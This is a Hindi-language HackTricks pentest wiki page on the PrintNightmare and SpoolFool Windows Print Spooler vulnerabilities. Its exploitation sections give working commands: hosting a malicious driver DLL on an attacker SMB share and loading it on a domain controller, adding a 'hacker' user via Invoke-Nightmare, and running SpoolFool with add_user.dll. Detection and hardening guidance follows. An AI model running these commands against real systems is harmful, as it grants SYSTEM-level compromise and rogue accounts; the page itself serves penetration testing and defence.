# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (विंडोज़ प्रिंट स्पूलर RCE/LPE)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare, Windows **प्रिंट स्पूलर** सेवा की कमजोरियों के एक समूह का सामूहिक नाम है, जो **SYSTEM के रूप में मनमाना कोड निष्पादन** की अनुमति देता है और, जब स्पूलर RPC के माध्यम से पहुँच योग्य हो, **डोमेन कंट्रोलर और फ़ाइल सर्वर पर रिमोट कोड निष्पादन (RCE)** की अनुमति देता है। सबसे व्यापक रूप से शोषित CVE हैं **CVE-2021-1675** (शुरुआत में LPE के रूप में वर्गीकृत) और **CVE-2021-34527** (पूर्ण RCE)। **CVE-2021-34481 (“Point & Print”)** और **CVE-2022-21999 (“SpoolFool”)** जैसी बाद की समस्याएँ साबित करती हैं कि हमले की सतह अभी भी पूरी तरह बंद होने से बहुत दूर है।

यदि आप स्पूलर के माध्यम से **प्रमाणीकरण के लिए बाध्य करने / रिले** के बारे में खोज रहे हैं, न कि **ड्राइवर-आधारित RCE/LPE** के बारे में, तो [प्रिंटर के ज़रिए प्रमाणीकरण के लिए बाध्य करने के दुरुपयोग पर यह अन्य पृष्ठ](printers-spooler-service-abuse.md) देखें। यह पृष्ठ **SYSTEM के रूप में ड्राइवर / DLL लोड करने** पर केंद्रित है।

अलग **फ़ॉर्म-एन्यूमरेशन हीप ओवरफ़्लो** और इसकी एडमिनिस्ट्रेटर-प्लस-`SeDebugPrivilege` इन-प्रोसेस पहुँच-सीमा के लिए, देखें [कॉलर द्वारा घोषित आउटपुट लंबाइयाँ और पीछे की ओर पैक की गई स्ट्रिंग्स](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings)।<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. असुरक्षित घटक और CVE

| वर्ष | CVE | संक्षिप्त नाम | प्रिमिटिव | टिप्पणियाँ |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|“प्रिंट नाइटमेयर #1”|LPE|जून 2021 CU में पैच किया गया, लेकिन CVE-2021-34527 ने इस पैच को बायपास कर दिया|
|2021|CVE-2021-34527|“प्रिंट नाइटमेयर”|RCE/LPE|`AddPrinterDriverEx` प्रमाणीकृत उपयोगकर्ताओं को रिमोट शेयर से ड्राइवर DLL लोड करने देता है; अगस्त 2021 के बाद, इसके लिए आमतौर पर कमजोर Point & Print नीतियों की आवश्यकता होती है|
|2021|CVE-2021-34481|“पॉइंट और प्रिंट”|LPE|गैर-व्यवस्थापक उपयोगकर्ताओं द्वारा अहस्ताक्षरित ड्राइवर इंस्टॉल करना|
|2022|CVE-2022-21999|“SpoolFool”|LPE|मनमानी डायरेक्टरी बनाना → DLL प्लांटिंग – 2021 के पैच के बाद भी काम करता है|

ये सभी **MS-RPRN / MS-PAR RPC विधियों** में से किसी एक (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) का दुरुपयोग करते हैं या **Point & Print** के भीतर विश्वास संबंधों का फायदा उठाते हैं।

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. शोषण तकनीकें

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 रिमोट डोमेन कंट्रोलर से समझौता (CVE-2021-34527)

प्रमाणित, लेकिन **गैर-विशेषाधिकार प्राप्त** डोमेन उपयोगकर्ता ये काम करके किसी रिमोट स्पूलर (अक्सर DC) पर मनमानी DLL को **NT AUTHORITY\SYSTEM** के रूप में चला सकता है:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

लोकप्रिय PoC में **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#), और **mimikatz** में Benjamin Delpy के `misc::printnightmare / lsa::addsid` मॉड्यूल शामिल हैं।

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 स्थानीय विशेषाधिकार वृद्धि (किसी भी समर्थित Windows पर, 2021-2024)

इसी API को **स्थानीय रूप से** कॉल करके `C:\Windows\System32\spool\drivers\x64\3\` से ड्राइवर लोड किया जा सकता है और SYSTEM विशेषाधिकार हासिल किए जा सकते हैं:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 पैच किए गए होस्ट पर आधुनिक ट्रायाज

पूरी तरह अपडेट किए गए होस्ट पर, सार्वजनिक PrintNightmare PoC अक्सर विफल हो जाते हैं, क्योंकि अब Windows डिफ़ॉल्ट रूप से प्रिंटर ड्राइवर इंस्टॉल करने की अनुमति **केवल प्रशासकों** को देता है (10 अगस्त, 2021 से `RestrictDriverInstallationToAdministrators=1`)। किसी लक्ष्य पर एक्सप्लॉइट आज़माने से पहले, जाँच लें कि क्या पुराने प्रिंटर परिनियोजन के लिए परिवेश में यह सुरक्षा बदलाव वापस किया गया है:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

आमतौर पर सबसे दिलचस्प दो कमज़ोर मान ये होते हैं:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Linux से, PoC चलाने से पहले तुरंत पुष्टि करें कि लक्ष्य संबंधित प्रिंट RPC इंटरफ़ेस उपलब्ध कराता है:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

कुछ नए सार्वजनिक टूल DLL भेजने से पहले अधिक सुरक्षित **जाँच/सूची** वर्कफ़्लो भी देते हैं:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> यदि कम विशेषाधिकार वाले उपयोगकर्ता के रूप में आपको `RPC_E_ACCESS_DENIED` (`0x8001011b`) मिलता है, तो आमतौर पर यह पोस्ट-2021 डिफ़ॉल्ट है, न कि ट्रांसपोर्ट विफलता।

> Windows 11 22H2+ और नए क्लाइंट बिल्ड में, रिमोट प्रिंटिंग डिफ़ॉल्ट रूप से **TCP पर RPC** का उपयोग करती है और **नेम्ड पाइप पर RPC** (`\PIPE\spoolss`) तब तक अक्षम रहता है, जब तक उसे स्पष्ट रूप से फिर से सक्षम न किया जाए। कुछ पुराने PoC और लैब नोट अब भी मानते हैं कि नेम्ड पाइप तक पहुँचा जा सकता है।<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 “पैच किए गए” नेटवर्क पर Package Point & Print का दुरुपयोग

कई एंटरप्राइज़ परिवेश 2021 के मूल पैच के बाद भी **नीति के कारण असुरक्षित** बने रहे, क्योंकि हेल्पडेस्क या प्रिंट-सर्वर वर्कफ़्लो में अब भी गैर-प्रशासक उपयोगकर्ताओं को ड्राइवर इंस्टॉल/अपडेट करने की आवश्यकता थी। व्यवहार में, आक्रामक रणनीति यह बन जाती है:

- यदि सुरक्षा संकेत पूरी तरह अक्षम हैं, तो **क्लासिक मनमाना-DLL PrintNightmare** अब भी सबसे छोटा रास्ता है।
- यदि `Only use Package Point and Print` सक्षम है, तो आमतौर पर आपको सीधे DLL डालने के बजाय **हस्ताक्षरित, पैकेज-अवेयर ड्राइवर** वाले रास्ते पर जाना होगा।<sup>[[3]](#references)</sup>
- 2024 के शोध से पता चला कि **`Package Point and Print - Approved servers` अपने आप में कोई मज़बूत विश्वास सीमा नहीं है**: यदि कोई हमलावर किसी स्वीकृत प्रिंट सर्वर के लिए नाम-समाधान को स्पूफ़ या हाइजैक कर सकता है, तो पीड़ितों को अब भी ऐसे दुर्भावनापूर्ण सर्वर की ओर मोड़ा जा सकता है जो नीति-जाँचों में सफल हो।<sup>[[4]](#references)</sup>
- UNC हार्डनिंग को ज़बरन RPC-over-SMB के साथ जोड़ना भी नाज़ुक हो सकता है, क्योंकि आधुनिक क्लाइंट **TCP पर RPC** पर वापस जा सकते हैं।<sup>[[4]](#references)</sup>

इसीलिए आधुनिक PrintNightmare-शैली के शोषण में अक्सर मूल 2021 PoC को ज्यों-का-त्यों दोहराने के बजाय **एंटरप्राइज़ प्रिंटर परिनियोजन नीति का दुरुपयोग** करना अधिक महत्वपूर्ण होता है।

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – 2021 के सुधारों को दरकिनार करना

Microsoft के 2021 पैच ने दूरस्थ ड्राइवर लोडिंग को रोका, लेकिन **डायरेक्टरी अनुमतियों को सुदृढ़ नहीं किया**। SpoolFool मनमानी डायरेक्टरी बनाने के लिए `SpoolDirectory` पैरामीटर का दुरुपयोग करता है, जो `C:\Windows\System32\spool\drivers\` के अंतर्गत होती है; फिर यह एक पेलोड DLL डालता है और स्पूलर को उसे लोड करने के लिए मजबूर करता है:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> यह एक्सप्लॉइट पूरी तरह पैच किए गए Windows 7 → Windows 11 और Server 2012R2 → 2022 सिस्टम पर, फ़रवरी 2022 के अपडेट से पहले, काम करता है<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. पहचान और हंटिंग

* **PrintService लॉग** – *Microsoft-Windows-PrintService/Operational* चैनल सक्षम करें और सफल तथा विफल, दोनों तरह के प्रयासों पर **Event ID 316** (ड्राइवर जोड़ा/अपडेट किया गया, इसमें आम तौर पर DLL के नाम शामिल होते हैं) पर नज़र रखें। संदिग्ध स्पूलर मॉड्यूल/ड्राइवर लोड विफलताओं के लिए इसके साथ **Event ID 808/811** भी देखें।
* **Sysmon** – जब पैरेंट प्रोसेस **spoolsv.exe** हो, तब `C:\Windows\System32\spool\drivers\*` के भीतर `Event ID 7` (इमेज लोड हुई) या `11/23` (फ़ाइल लिखी/हटाई गई) पर नज़र रखें।
* **प्रोसेस वंशावली** – जब भी **spoolsv.exe** , `cmd.exe`, `rundll32.exe`, PowerShell या किसी भी अप्रत्याशित अहस्ताक्षरित चाइल्ड प्रोसेस को शुरू करे, अलर्ट करें।
* **नेटवर्क टेलीमेट्री** – `spoolsv.exe` से हमलावर-नियंत्रित शेयर्स पर होने वाले अप्रत्याशित SMB फ़ेच, या उन सर्वरों से असामान्य प्रिंटर RPC ट्रैफ़िक जो प्रिंट सर्वर की तरह काम नहीं करने चाहिए, दोनों ही उच्च-सिग्नल संकेत हैं।

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. शमन और सुदृढ़ीकरण

1. **पैच!** – Print Spooler सेवा इंस्टॉल वाले प्रत्येक Windows होस्ट पर नवीनतम संचयी अपडेट लागू करें।
2. **जहाँ आवश्यक न हो, वहाँ स्पूलर अक्षम करें**, विशेष रूप से डोमेन कंट्रोलर पर:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **स्थानीय प्रिंटिंग की अनुमति देते हुए दूरस्थ कनेक्शन अवरुद्ध करें** – Group Policy: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`।
4. **Point & Print को केवल एडमिन के लिए रखें** , यह सेट करके:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   विस्तृत मार्गदर्शन Microsoft KB5005652 में है<sup>[[1]](#references)</sup>
5. यदि व्यावसायिक आवश्यकताओं के कारण `RestrictDriverInstallationToAdministrators=0` रखना अनिवार्य हो, तो हर दूसरी प्रिंटर नीति को **केवल आंशिक शमन** मानें। कम-से-कम, **पैकेज-अवेयर ड्राइवरों** को प्राथमिकता दें, **केवल Package Point and Print का उपयोग करें** सक्षम करें, और **Package Point and Print - स्वीकृत सर्वर** को स्पष्ट रूप से निर्दिष्ट इन-फ़ॉरेस्ट प्रिंट सर्वरों तक सीमित रखें।<sup>[[3]](#references)</sup>
6. टूटे हुए प्रिंटर मैपिंग ठीक करने के लिए **प्रिंटर RPC गोपनीयता को वापस अक्षम न करें**। जिन परिवेशों में `RpcAuthnLevelPrivacyEnabled=0` सेट है, वे **CVE-2021-1678** के लिए जोड़ा गया सुदृढ़ीकरण वापस ले रहे हैं; इसलिए आम तौर पर किसी सुरक्षा आकलन के दौरान उनकी अतिरिक्त जाँच की जानी चाहिए।<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. संबंधित शोध / टूल

* [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules) मॉड्यूल
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – `-check`, `-list` और `-delete` मोड वाला मानक Impacket कार्यान्वयन
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – अंतर्निहित SMB डिलीवरी, अनेक लक्ष्यों के समर्थन और `MS-RPRN` / `MS-PAR`, दोनों मोड वाला रैपर
* शार्पप्रिंट नाइटमेयर (C#) / इनवोक-नाइटमेयर (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – पैकेज Point & Print के माध्यम से अपना असुरक्षित प्रिंटर ड्राइवर लाकर उसका दुरुपयोग करना
* SpoolFool एक्सप्लॉइट और लेख
* SpoolFool और स्पूलर की अन्य खामियों के लिए 0patch माइक्रोपैच

यदि आप ड्राइवर लोड करने के बजाय स्पूलर के ज़रिए **प्रमाणीकरण के लिए बाध्य** करना चाहते हैं, तो [प्रिंटर स्पूलर सेवा का दुरुपयोग](printers-spooler-service-abuse.md) पर जाएँ।

---

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Microsoft – KB5005652: नए Point & Print डिफ़ॉल्ट ड्राइवर इंस्टॉलेशन व्यवहार को प्रबंधित करें](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [ओलिवर ल्याक – SpoolFool: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – 2024 में PrintNightmare के लिए एक व्यावहारिक मार्गदर्शिका](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmare अभी खत्म नहीं हुआ है](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - ER 11 का रिवर्सिंग का फायदा उठाना (पूरा शोध PDF)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
